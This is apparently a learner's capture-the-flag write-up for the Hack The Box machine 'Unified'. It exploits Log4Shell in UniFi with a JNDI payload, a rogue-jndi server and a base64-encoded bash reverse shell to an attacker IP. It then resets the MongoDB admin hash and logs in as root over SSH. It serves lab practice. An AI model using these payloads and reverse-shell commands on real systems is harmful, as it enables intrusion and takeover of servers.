# Unified

#### **About**

Unified is a very easy Linux machine that demonstrates the exploitation of the Log4Shell (CVE-2021-44228) vulnerability in the UniFi Network application. Enumeration reveals a vulnerable UniFi instance where a remote execution can be achieved by crafting and injecting a JNDI payload into a POST request. Then a local MongoDB database can be leveraged to reset the administrator password and gain access to the UniFi admin panel. Plaintext SSH credentials can be discovered in the application settings leading to final privilege escalation.

Step 1 enumeration

using nmap to scan than try to search the web server because the nmap result include port 80 and 8443 it prompt us to search web server. And we can get some information of tittle in the page and nmap result  

```powershell
nmap -sC -sV -Pn <target IP>
```

![VirtualBox_Parrot HTB_21_11_2026_14_46_09.png](Unified/064dc0ef-b213-4f63-b220-acbe19293082.png)

After get a web server, the version of the software that running can be found in the web page

![VirtualBox_Parrot HTB_21_11_2026_14_48_20.png](Unified/c0649efc-84b5-4f37-ab4a-5dfc0b581c2b.png)

Step 2 researching **Vulnerabilities**

**Log4Shell (CVE-2021-44228)** is **a critical zero-day remote code execution (RCE) vulnerability in the widely used Java logging library Apache Log4j 2** (CVSS 3.1 score: 10.0). Discovered in late November 2021 and publicly disclosed in December 2021, it allows attackers to run arbitrary code on vulnerable servers simply by getting specific text written into application logs. [[1](https://nvd.nist.gov/vuln/detail/cve-2021-44228), [2](https://en.wikipedia.org/wiki/Log4Shell), [3](https://developers.redhat.com/articles/2024/10/23/log4shell-vulnerability-shook-world-software-development), [4](https://www.youtube.com/watch?v=w2F67LbEtnk&t=397)]

for more comprehensive breakdown, check out [https://en.wikipedia.org/wiki/Log4Shell](https://en.wikipedia.org/wiki/Log4Shell)

Step 3 burp suite

Use the burp suite http history of proxy function to found /api/login and send to the repeater that type the payloads 

```powershell
 "${jndi:ldap://10.10.15.173/test}"
```

![VirtualBox_Parrot HTB_21_11_2026_15_06_26.png](Unified/VirtualBox_Parrot_HTB_21_11_2026_15_06_26.png)

At the same time, type <code> this step is order to proved log4shell vulnerabilities 

```powershell
sudo tcpdump -i tun0 port 389
```

![VirtualBox_Parrot HTB_21_11_2026_15_12_42.png](Unified/6092060c-4d01-45db-b900-08185aefc75a.png)

Now the log4shell had been proved than click  ctrl+c to close the tcpdump 

step 4 exploiting vulnerabilities

FIRST, setup the environment variables to ready  

```bash
git clone <https://github.com/veracode-research/rogue-jndi>
cd rogue-jndi
mvn package
```

![VirtualBox_Parrot HTB_21_11_2026_15_24_14.png](Unified/VirtualBox_Parrot_HTB_21_11_2026_15_24_14.png)

and build a reverse shell payloads, after this command you will got a base64 that mean is the reverse shell encode by base64. And start rogue-jndi-master with <code2>. Meanwhile, start <code3>

```bash
echo 'bash -c "bash -i >& /dev/tcp/10.10.15.173/4444 0>&1"' | base64
```

```bash
java -jar target/RogueJndi-1.1.jar --command "bash -c {echo,YmFz...}|{base64,-d}|{bash,-i}" --hostname 10.10.15.173
```

```bash
sudo nc -lvnp 4444
```

![image.png](Unified/image.png)

ATTENTTION, the <code1> (reverse shell ) and <code3> must be make sure the same port 4444 or other port .another one is the <code1> and <code2> tun0 IP. So now ,use  burp suite repeater change the payloads. The o=tomcat is found in the Rogue while you need to add the port 1389 after the tun0 IP .If don’t add the port it will going to port 389 like the test (tcpdump) above. Now ,shell will connect back to us that can look into, maybe the flag can be found there.

```bash
"${jndi:ldap://10.10.15.173:1389/o=tomcat}"
```

![VirtualBox_Parrot HTB_21_11_2026_15_53_38.png](Unified/5967241d-f08a-4e2d-953b-bd86a03c548e.png)

---

step 5 privilege escalation

In this situation, the first step is check the processes use <code1> to  found what port run for  MongoDB . MongoDB is a database so lets attempt to interact with it. 

```bash
ps aux | grep mongo
```

![VirtualBox_Parrot HTB_21_11_2026_16_02_30.png](Unified/82c40e84-c9b4-4877-a7b0-27b44ac6a5a4.png)

```bash
mongo --port 27117
show dbs
use ace
show collections
db.admin.find().forEach(printjson)
db.admin.update({"_id":ObjectId("61ce...")},{$set:{"x_shadow":"$6$..."}})'#the x_shadow header is $6$ that mean it is a hash SHA-512
#,and the web server provide reset password function so we can try to generate a new hash to login the web server using user account administrator
mmkpasswd -m sha-512 <what password you want>
```

![VirtualBox_Parrot HTB_21_11_2026_16_34_24.png](Unified/fa0ab0df-a26d-4ef8-b7b4-3fc74cfe282e.png)

after login go to the setting > sites and scroll down , the root and his password will got. And in  step 1, the nmap scan found ssh server maybe we can try to login.<code1>

```bash
ssh root@<target IP>
```

![VirtualBox_Parrot HTB_21_11_2026_16_39_33.png](Unified/VirtualBox_Parrot_HTB_21_11_2026_16_39_33.png)

---

Congratulations get the flag, you are finished unified box!